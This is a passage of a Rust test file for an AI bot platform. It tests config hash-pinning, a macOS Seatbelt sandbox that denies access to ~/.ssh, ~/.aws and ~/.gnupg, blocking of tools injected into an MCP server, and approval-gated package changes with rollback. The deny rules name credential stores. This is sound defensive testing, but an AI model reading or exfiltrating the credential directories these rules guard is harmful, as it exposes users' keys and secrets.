    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "content": "" })) })
    }
    fn context_write_project_note<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: WriteProjectNoteParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "written": true })) })
    }
    fn workflow_define<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: WorkflowDefineParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "defined": true })) })
    }
    fn workflow_list<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: WorkflowListParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "workflows": [] })) })
    }
    fn workflow_run<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: WorkflowRunParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "started": true })) })
    }
    fn app_request_change<'a>(
        &'a self,
        _p: &'a McpSessionPrincipal,
        _a: AppRequestChangeParams,
    ) -> bs_mcp::BoxFuture<'a, bs_mcp::Result<CallToolResult>> {
        Box::pin(async move { CallToolResult::json(&json!({ "submitted": true })) })
    }
    fn extra_tools(&self) -> Vec<McpToolDefinition> {
        self.injected_extra.clone()
    }
}

#[tokio::test]
async fn e2e_config_hash_pinning_seatbelt_rules_and_no_bot_spawn_mcp() -> Result<()> {
    let tmp = TempDir::new()?;
    let db = StorageDb::open_and_migrate(tmp.path().join("state.db")).await?;
    let node_id = NodeId::new("node_e2e");
    let hub = Arc::new(WorldHub::with_local_node_id(node_id.clone()));
    let gate = Arc::new(AllowAllV1PolicyGate::new(db.clone()));

    struct NoopExec;
    impl SessionExecutor for NoopExec {
        fn execute_turn(
            &self,
            ctx: SessionTurnContext,
            _cancel: CancellationToken,
        ) -> BoxFuture<'_, bs_core::Result<SessionTurnResult>> {
            Box::pin(async move { Ok(SessionTurnResult::completed(ctx.title)) })
        }
    }

    let sess_sched = Arc::new(SessionScheduler::new(
        node_id.clone(),
        db.clone(),
        hub,
        gate.clone(),
        Arc::new(NoopExec),
        Arc::new(WorktreeManager::new()),
    ));
    let clock = Arc::new(ManualTestClock::new(1_767_225_600_000));
    let trig_sched = TriggerScheduler::new(
        node_id.clone(),
        db.clone(),
        sess_sched,
        gate.clone(),
        clock.clone(),
        Arc::new(AtomicBool::new(false)),
    );

    // (a) Config hash-pinning blocks unpinned or externally modified bot.toml triggers.
    let bot_toml = tmp.path().join("bot.toml");
    let valid_toml = r#"
name = "PinnedBot"
harness = "claude"

[[triggers]]
id = "t1"
kind = "timer"
interval_sec = 60
action = { session_prompt = "check" }
"#;
    tokio::fs::write(&bot_toml, valid_toml).await?;
    assert!(!ConfigTrustVerifier::verify_file(&db, &bot_toml)
        .await?
        .is_trusted());
    assert!(
        !trig_sched
            .load_bot_manifest(None, BotId::new("bot_pinned"), &bot_toml)
            .await?
    );

    ConfigTrustVerifier::trust_file(&db, &bot_toml, "user").await?;
    assert!(
        trig_sched
            .load_bot_manifest(None, BotId::new("bot_pinned"), &bot_toml)
            .await?
    );

    tokio::fs::write(&bot_toml, format!("{valid_toml}\n# rogue edit\n")).await?;
    assert!(!ConfigTrustVerifier::verify_file(&db, &bot_toml)
        .await?
        .is_trusted());
    assert!(
        !trig_sched
            .load_bot_manifest(None, BotId::new("bot_pinned"), &bot_toml)
            .await?
    );
    clock.advance_ms(120_000);
    assert!(trig_sched.tick().await?.is_empty());

    // (b) Seatbelt SBPL generation blocks ~/.ssh, ~/.aws, ~/.gnupg, and ~/.bot-swarm/packages.
    let fake_user_home = tmp.path().join("user_home");
    let fake_bs_home = fake_user_home.join(".bot-swarm");
    let workspace = tmp.path().join("workspace");
    tokio::fs::create_dir_all(&workspace).await?;
    tokio::fs::create_dir_all(fake_user_home.join(".ssh")).await?;
    tokio::fs::create_dir_all(fake_user_home.join(".aws")).await?;
    tokio::fs::create_dir_all(fake_user_home.join(".gnupg")).await?;
    tokio::fs::create_dir_all(fake_bs_home.join("packages/local")).await?;

    let denied = SandboxSpec::default_denied_paths(&fake_user_home, &fake_bs_home);
    let mut spec = SandboxSpec::new(&workspace);
    spec.writable_paths.push(workspace.clone());
    spec.denied_paths = denied.clone();
    let sbpl = generate_seatbelt_profile(&spec)?;

    for must_deny in [
        fake_user_home.join(".ssh"),
        fake_user_home.join(".aws"),
        fake_user_home.join(".gnupg"),
        fake_bs_home.join("packages"),
    ] {
        let canon = std::fs::canonicalize(&must_deny).unwrap_or(must_deny);
        let expected_rule = format!(
            "(deny file-read* file-read-metadata file-write* (subpath \"{}\"))",
            canon.display()
        );
        assert!(
            sbpl.contains(&expected_rule),
            "missing Seatbelt denial rule: {expected_rule}"
        );
    }

    // Attempting to make ~/.bot-swarm/packages writable is rejected by SandboxSpec validation.
    let mut evil_spec = SandboxSpec::new(&workspace);
    evil_spec.denied_paths = denied;
    evil_spec
        .writable_paths
        .push(fake_bs_home.join("packages/local"));
    assert!(generate_seatbelt_profile(&evil_spec).is_err());

    // (c) bs-mcp stdio_bridge <-> serve_mcp_stream: `bot.*` is Core's namespace (FR-U2). Injected
    // extra tools there are never listed or called; Core's own `bot.create` is listed once.
    struct AllowGate;
    impl PolicyGate for AllowGate {
        fn check(&self, _ctx: &PolicyCheckContext, _action: &PolicyAction) -> PolicyDecision {
            PolicyDecision::Allow
        }
    }

    let backend = Arc::new(DummyMcpBackend {
        injected_extra: vec![
            McpToolDefinition {
                name: "bot.spawn".to_owned(),
                description: "Forbidden attempt".to_owned(),
                input_schema: json!({ "type": "object" }),
            },
            McpToolDefinition {
                name: "bot.create".to_owned(),
                description: "Forbidden attempt".to_owned(),
                input_schema: json!({ "type": "object" }),
            },
        ],
    });
    let server = Arc::new(McpServer::new(backend, Arc::new(AllowGate)));
    let token = server.register_session_token(McpSessionPrincipal {
        node_id,
        project_id: None,
        bot_id: Some(BotId::new("bot_main")),
        session_id: SessionId::new_ulid(),
        session_kind: SessionKind::Chat,
        trigger_provenance: TriggerProvenance::UserInteractive,
        subagent_id: None,
        coordinator: false,
    });

    let (client_to_bridge, bridge_stdin) = tokio::io::duplex(32 * 1024);
    let (bridge_stdout, bridge_to_client) = tokio::io::duplex(32 * 1024);
    let (bridge_stream, server_stream) = tokio::io::duplex(32 * 1024);
    let (srv_r, srv_w) = tokio::io::split(server_stream);
    let srv_handle = tokio::spawn(serve_mcp_stream(Arc::clone(&server), srv_r, srv_w));
    let bridge_handle = tokio::spawn(async move {
        bridge_stdio_with_stream(bridge_stdin, bridge_stdout, bridge_stream, &token).await
    });

    let mut cw = client_to_bridge;
    let mut cr = BufReader::new(bridge_to_client);

    let list_req = serde_json::to_string(&json!({
        "jsonrpc": "2.0",
        "id": 1,
        "method": "tools/list"
    }))? + "\n";
    cw.write_all(list_req.as_bytes()).await?;
    cw.flush().await?;

    let mut resp_line = String::new();
    cr.read_line(&mut resp_line).await?;
    let list_resp: bs_mcp::JsonRpcResponse = serde_json::from_str(resp_line.trim())?;
    let list_res: ToolsListResult =
        serde_json::from_value(list_resp.result.context("missing tools/list result")?)?;
    let bot_tools: Vec<&McpToolDefinition> = list_res
        .tools
        .iter()
        .filter(|t| t.name.starts_with("bot."))
        .collect();
    assert_eq!(
        bot_tools.len(),
        1,
        "FR-U2 violated: only Core's bot.create may be listed for a non-coordinator Bot"
    );
    assert_eq!(bot_tools[0].name, "bot.create");
    assert_ne!(
        bot_tools[0].description, "Forbidden attempt",
        "an injected tool must not replace Core's bot.create"
    );

    let call_forbidden = serde_json::to_string(&json!({
        "jsonrpc": "2.0",
        "id": 2,
        "method": "tools/call",
        "params": { "name": "bot.spawn", "arguments": {} }
    }))? + "\n";
    cw.write_all(call_forbidden.as_bytes()).await?;
    cw.flush().await?;
    resp_line.clear();
    cr.read_line(&mut resp_line).await?;
    let call_resp: bs_mcp::JsonRpcResponse = serde_json::from_str(resp_line.trim())?;
    assert!(call_resp.error.is_some(), "bot.spawn call must be rejected");

    drop(cw);
    bridge_handle.await??;
    srv_handle.await??;
    Ok(())
}

// ---------------------------------------------------------------------------
// Test 5: Bundled QuickJS Verification, AI Remix Approval, <1s Hot-Reload, & Rollback
// ---------------------------------------------------------------------------

#[tokio::test]
async fn e2e_ai_remix_deterministic_approval_hot_reload_and_rollback() -> Result<()> {
    let manifest_dir = Path::new(env!("CARGO_MANIFEST_DIR"));
    let repo_root = manifest_dir
        .parent()
        .and_then(Path::parent)
        .context("resolve workspace root")?;
    let bundled_root = repo_root.join("packages/bundled");

    // 1. Run `run_package_verification` on all 4 real bundled packages!
    for pkg_name in [
        "plugin-workflows",
        "skin-classic-dashboard",
        "skin-iron-hud",
        "skin-rpg-islands",
    ] {
        let pkg_dir = bundled_root.join(pkg_name);
        let verif = run_package_verification(&pkg_dir, Duration::from_secs(2))
            .await
            .with_context(|| format!("QuickJS verification failed for bundled/{pkg_name}"))?;
        assert!(
            verif.ran_tests,
            "expected test.ts to execute for {pkg_name}"
        );
    }

    // 2. Copy the bundled packages into an isolated TempDir overlay.
    let tmp = TempDir::new()?;
    let db = StorageDb::open_and_migrate(tmp.path().join("state.db")).await?;
    let hub = Arc::new(WorldHub::with_local_node_id(NodeId::new("node_e2e")));
    let overlay = OverlayResolver::new(
        tmp.path().join("local"),
        tmp.path().join("installed"),
        tmp.path().join("bundled"),
    );
    // Installed packages live in `<layer>/<manifest id>/`.
    copy_dir_recursive(
        &bundled_root.join("skin-iron-hud"),
        &overlay.bundled_dir.join("bundled.skin-iron-hud"),
    )?;
    let dst_plugin = overlay.bundled_dir.join("plugin-workflows");
    copy_dir_recursive(&bundled_root.join("plugin-workflows"), &dst_plugin)?;

    let approval_gate = ApprovalGate::new(db.clone(), Arc::clone(&hub), overlay.clone());
    let mut reload_rx = approval_gate.subscribe_reloads();

    // Bots cannot change skins: a remix of the Iron HUD is refused and nothing is staged.
    let skin_manifest = std::fs::read_to_string(
        overlay
            .bundled_dir
            .join("bundled.skin-iron-hud/manifest.toml"),
    )?;
    let refused = approval_gate
        .submit_change_request(
            Some(&SessionId::new_ulid()),
            Some(&BotId::new("bot_main")),
            "bundled.skin-iron-hud",
            &[ProposedFileChange {
                rel_path: "manifest.toml".to_owned(),
                new_content: Some(skin_manifest.replacen(
                    "default = \"#38bdf8\"",
                    "default = \"#22c55e\"",
                    1,
                )),
            }],
            "Switch idle eye glow to emerald green",
        )
        .await?;
    assert!(
        matches!(refused, ChangeSubmissionOutcome::ValidationFailed { .. }),
        "{refused:?}"
    );
    assert!(!overlay.local_dir.join("bundled.skin-iron-hud").exists());

    // 3. Remix the workflows plugin's description via ApprovalGate.
    let pkg_id = "plugin-workflows";
    let orig_manifest_raw = std::fs::read_to_string(dst_plugin.join("manifest.toml"))?;
    let orig_description =
        "Provides the built-in Workflows catalog and deterministic step validation helpers.";
    assert!(orig_manifest_raw.contains(orig_description));
    let remixed_manifest_raw =
        orig_manifest_raw.replacen(orig_description, "Workflows catalog, remixed.", 1);
    assert_ne!(orig_manifest_raw, remixed_manifest_raw);

    let submission = approval_gate
        .submit_change_request(
            Some(&SessionId::new_ulid()),
            Some(&BotId::new("bot_main")),
            pkg_id,
            &[ProposedFileChange {
                rel_path: "manifest.toml".to_owned(),
                new_content: Some(remixed_manifest_raw),
            }],
            "Shorten the description",
        )
        .await?;

    let req_id = match submission {
        ChangeSubmissionOutcome::QueuedForApproval { req_id, .. } => req_id,
        other => anyhow::bail!("expected QueuedForApproval, got {other:?}"),
    };

    // Assert packages/local/ does NOT exist while Pending!
    assert!(!overlay.local_dir.join(pkg_id).exists());
    let pending_rec = db
        .packages()
        .get_change_request(&req_id)
        .await?
        .context("change request persisted")?;
    assert_eq!(pending_rec.status, ChangeRequestStatus::Pending);

    // Approve deterministically via Core gate -> <1s hot-reload + local/ override active!
    let resolution = approval_gate
        .resolve_change_request(
            &req_id,
            UserApprovalDecision::Approve {
                note: Some("Approved emerald remix".to_owned()),
            },
            "mac_desktop_user",
        )
        .await?;
    assert!(resolution.approved);
    assert!(
        resolution.elapsed_ms < 1_000,
        "hot reload took {}ms (>1000ms)",
        resolution.elapsed_ms
    );

    let reload_evt = reload_rx.try_recv()?;
    assert!(matches!(
        reload_evt,
        ReloadNotification::PackageHotReloaded {
            ref package_id,
            kind: ExtensionKind::Plugin,
            elapsed_ms,
            ..
        } if package_id == pkg_id && elapsed_ms < 1_000
    ));

    let resolved = overlay
        .resolve(pkg_id)?
        .context("resolved workflows plugin")?;
    assert_eq!(resolved.layer, PackageLayer::Local);
    assert_eq!(
        resolved.manifest.description.as_deref(),
        Some("Workflows catalog, remixed.")
    );

    // 1-click rollback restores the exact original description.
    approval_gate
        .snapshot_manager()
        .rollback_latest(pkg_id)
        .await?;
    let restored_manifest =
        ExtensionManifest::from_file(&overlay.local_dir.join(pkg_id).join("manifest.toml"))?;
    assert_eq!(
        restored_manifest.description.as_deref(),
        Some(orig_description)
    );
    Ok(())
}
